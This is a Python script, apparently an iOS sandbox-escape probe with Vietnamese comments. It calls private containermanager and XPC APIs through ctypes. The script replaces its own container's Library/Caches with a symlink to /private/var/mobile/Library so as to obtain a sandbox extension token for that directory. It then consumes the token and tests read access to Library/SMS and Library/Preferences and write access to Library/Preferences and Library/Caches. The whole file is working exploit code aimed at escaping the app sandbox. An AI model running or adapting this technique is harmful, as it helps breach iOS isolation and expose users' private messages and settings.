#!/usr/bin/env python3
"""
mg_probe_v2.py — sandbox probe tập trung /private/var/mobile/Library

FIX so với v1:
  #1  Query APP's OWN data container (Data/Application/...) — KHÔNG phải AppGroup.
      v1: class=7+group.libterm trả Shared/AppGroup/... (không có token, không
      resolve symlink) → trick vô nghĩa.
  #2  Enumerate class 0..11 KHÔNG group ids → tìm class trả Data/Application.
  #3  Enumerate part 0..4 → tìm part nào là /Caches.
  #4  Write test đúng: O_WRONLY|O_CREAT|O_EXCL (v1 dùng O_WRONLY → ENOENT vô nghĩa).
  #5  Try nhiều (part, flags) để trigger symlink resolution.

Chạy: python3 -u mg_probe_v2.py
"""

import ctypes, errno, os, sys

TARGET_LIBRARY = "/private/var/mobile/Library"
APP_GROUP      = "group.libterm"

cm   = ctypes.CDLL('/usr/lib/system/libsystem_containermanager.dylib')
xpc  = ctypes.CDLL('/usr/lib/system/libxpc.dylib')
libc = ctypes.CDLL('libSystem.dylib')

libc.sandbox_extension_consume.restype  = ctypes.c_int64
libc.sandbox_extension_consume.argtypes = [ctypes.c_char_p]
libc.sandbox_extension_release.restype  = ctypes.c_int
libc.sandbox_extension_release.argtypes = [ctypes.c_int64]
libc.free.argtypes                      = [ctypes.c_void_p]

xpc.xpc_array_create.restype        = ctypes.c_void_p
xpc.xpc_array_create.argtypes       = [ctypes.c_void_p, ctypes.c_size_t]
xpc.xpc_string_create.restype       = ctypes.c_void_p
xpc.xpc_string_create.argtypes      = [ctypes.c_char_p]
xpc.xpc_array_append_value.restype  = None
xpc.xpc_array_append_value.argtypes = [ctypes.c_void_p, ctypes.c_void_p]
xpc.xpc_release.restype             = None
xpc.xpc_release.argtypes            = [ctypes.c_void_p]

cm.container_query_create.restype                 = ctypes.c_void_p
cm.container_query_create.argtypes                = []
cm.container_query_set_class.restype              = None
cm.container_query_set_class.argtypes             = [ctypes.c_void_p, ctypes.c_uint64]
cm.container_query_set_group_identifiers.restype  = None
cm.container_query_set_group_identifiers.argtypes = [ctypes.c_void_p, ctypes.c_void_p]
cm.container_query_operation_set_part.restype     = None
cm.container_query_operation_set_part.argtypes    = [ctypes.c_void_p, ctypes.c_uint64]
cm.container_query_operation_set_flags.restype    = None
cm.container_query_operation_set_flags.argtypes   = [ctypes.c_void_p, ctypes.c_uint64]
cm.container_query_get_single_result.restype      = ctypes.c_void_p
cm.container_query_get_single_result.argtypes     = [ctypes.c_void_p]
cm.container_query_free.restype                   = None
cm.container_query_free.argtypes                  = [ctypes.c_void_p]
cm.container_object_get_path.restype              = ctypes.c_char_p
cm.container_object_get_path.argtypes             = [ctypes.c_void_p]
cm.container_copy_sandbox_token.restype           = ctypes.c_void_p
cm.container_copy_sandbox_token.argtypes          = [ctypes.c_void_p]
cm.container_object_free.restype                  = None
cm.container_object_free.argtypes                 = [ctypes.c_void_p]


def q(klass, groups=None, part=None, flags=None):
    qq = cm.container_query_create()
    if not qq: return None, None, "query_create NULL"
    cm.container_query_set_class(qq, klass)
    if groups:
        arr = xpc.xpc_array_create(None, 0)
        for g in groups:
            sv = xpc.xpc_string_create(g.encode())
            xpc.xpc_array_append_value(arr, sv)
            xpc.xpc_release(sv)
        cm.container_query_set_group_identifiers(qq, arr)
        xpc.xpc_release(arr)
    if part  is not None: cm.container_query_operation_set_part(qq, part)
    if flags is not None: cm.container_query_operation_set_flags(qq, flags)
    obj = cm.container_query_get_single_result(qq)
    if not obj:
        cm.container_query_free(qq)
        return None, None, "get_single_result NULL"
    p = cm.container_object_get_path(obj)
    t = cm.container_copy_sandbox_token(obj)
    path = ctypes.string_at(p).decode() if p else None
    tok  = None
    if t:
        try: tok = ctypes.string_at(t).decode(errors="replace")
        finally: libc.free(t)
    cm.container_object_free(obj)
    cm.container_query_free(qq)
    return path, tok, None


def tok_paths(tok):
    return [x for x in (tok or "").split(";") if x.startswith("/")]


def sec(t):
    print("\n" + "="*60); print(t); print("="*60, flush=True)


def try_read(path, label):
    try:
        with open(path, "rb") as f: f.read(1)
        print(f"  {label:40s} READ=OK", flush=True)
        return True
    except OSError as e:
        print(f"  {label:40s} READ=ERR errno={e.errno} ({errno.errorcode.get(e.errno,'?')})", flush=True)
        return False


def try_write(dir_path, label):
    """Test write vào DIRECTORY bằng cách tạo + xóa file probe."""
    f = os.path.join(dir_path, ".probe_write_test")
    try: os.unlink(f)
    except OSError: pass
    try:
        fd = os.open(f, os.O_WRONLY | os.O_CREAT | os.O_EXCL, 0o600)
        os.close(fd)
        try: os.unlink(f)
        except OSError: pass
        print(f"  {label:40s} WRITE=OK", flush=True)
        return True
    except OSError as e:
        print(f"  {label:40s} WRITE=ERR errno={e.errno} ({errno.errorcode.get(e.errno,'?')})", flush=True)
        return False


def main():
    sec("0. Process")
    print(f"  uid={os.getuid()}  cwd={os.getcwd()}", flush=True)

    # ---- 1. Find APP_DATA class (no group ids) ----
    sec("1. Enumerate container classes (KHÔNG group ids)")
    print("  → tìm class trả path chứa '/Data/Application/'", flush=True)
    data_class, data_path = None, None
    for k in range(0, 12):
        p, t, e = q(k)
        tag = ""
        if p:
            if "/Data/Application/" in p:     tag = "  ★ APP_DATA"
            elif "/Shared/AppGroup/" in p:    tag = "  (AppGroup)"
            elif "/Shared/SystemGroup/" in p: tag = "  (SystemGroup)"
        tl = len(t) if t else 0
        print(f"  class={k:2d} tok_len={tl:4d} {p}  {e or ''}{tag}", flush=True)
        if p and "/Data/Application/" in p and data_class is None:
            data_class, data_path = k, p

    if not data_path:
        print("\n  Fallback: thử với group ids...")
        for k in range(0, 12):
            p, t, e = q(k, groups=[APP_GROUP])
            if p: print(f"  class={k:2d}+group → {p}")

    if not data_path:
        print("\n  [FATAL] Không tìm được APP_DATA container. Dừng.")
        return

    print(f"\n  ★ APP_DATA: class={data_class}", flush=True)
    print(f"    path={data_path}", flush=True)

    # ---- 2. Find CACHES part ----
    sec("2. Enumerate part values (flags=0x8100000000)")
    part_caches = None
    for part in range(0, 5):
        p, t, e = q(data_class, part=part, flags=0x8100000000)
        tl = len(t) if t else 0
        tag = ""
        if p and p.endswith("/Caches"):
            tag = "  ★ CACHES"
            if part_caches is None: part_caches = part
        print(f"  part={part} tok_len={tl:4d} {p}  {e or ''}{tag}", flush=True)

    # ---- 3. Baseline: mobile/Library (no token) ----
    sec("3. Baseline: mobile/Library (KHÔNG token)")
    try_read(TARGET_LIBRARY + "/Caches",      "Library/Caches")
    try_read(TARGET_LIBRARY + "/Preferences", "Library/Preferences")
    try_read(TARGET_LIBRARY + "/SMS",         "Library/SMS")

    # ---- 4. Symlink trick ----
    sec("4. Symlink trick (trên APP_DATA container)")
    caches_path = data_path + "/Library/Caches"
    bak_path    = data_path + "/Library/Caches.probe_bak"

    print(f"  caches: {caches_path}")
    print(f"  target: {TARGET_LIBRARY}")

    os.makedirs(os.path.dirname(caches_path), exist_ok=True)
    if os.path.lexists(bak_path):     os.unlink(bak_path)
    if os.path.islink(caches_path):   os.unlink(caches_path)
    if not os.path.exists(caches_path): os.makedirs(caches_path)

    good_token = None
    try:
        os.rename(caches_path, bak_path)
        os.symlink(TARGET_LIBRARY, caches_path)
        print("  symlink installed", flush=True)

        parts_to_try = ([part_caches] if part_caches is not None else []) + [0, 1, 2, 3, 4]
        seen = set()
        for part in parts_to_try:
            if part in seen: continue
            seen.add(part)
            for flags in [0x8100000000, 0x900000001, 0x900000000, 0x800000000, None]:
                p, t, e = q(data_class, part=part, flags=flags)
                tl = len(t) if t else 0
                tps = tok_paths(t)
                match = any(TARGET_LIBRARY in x for x in tps)
                print(f"  part={part} flags={flags if flags is None else hex(flags)} tok_len={tl} paths={tps[:2]}{' ★MATCH' if match else ''}", flush=True)
                if match:
                    good_token = t
                    break
            if good_token: break
    finally:
        if os.path.islink(caches_path):   os.unlink(caches_path)
        if os.path.lexists(bak_path):     os.rename(bak_path, caches_path)
        print("  symlink restored", flush=True)

    # ---- 5. Consume + read/write ----
    sec("5. Consume token + test mobile/Library")
    handles = []
    if good_token:
        h = libc.sandbox_extension_consume(good_token.encode())
        print(f"  consume → handle={h}", flush=True)
        if h >= 0: handles.append(h)
    else:
        print("  không có token khớp mobile/Library", flush=True)

    print("\n  READ:", flush=True)
    try_read(TARGET_LIBRARY + "/Caches",      "Library/Caches")
    try_read(TARGET_LIBRARY + "/Preferences", "Library/Preferences")
    try_read(TARGET_LIBRARY + "/SMS",         "Library/SMS")

    print("\n  WRITE (directory-level, O_CREAT|O_EXCL):", flush=True)
    try_write(TARGET_LIBRARY + "/Preferences", "Library/Preferences")
    try_write(TARGET_LIBRARY + "/Caches",      "Library/Caches")

    for h in handles:
        libc.sandbox_extension_release(h)
        print(f"  released {h}", flush=True)

    sec("DONE")


if __name__ == "__main__":
    main()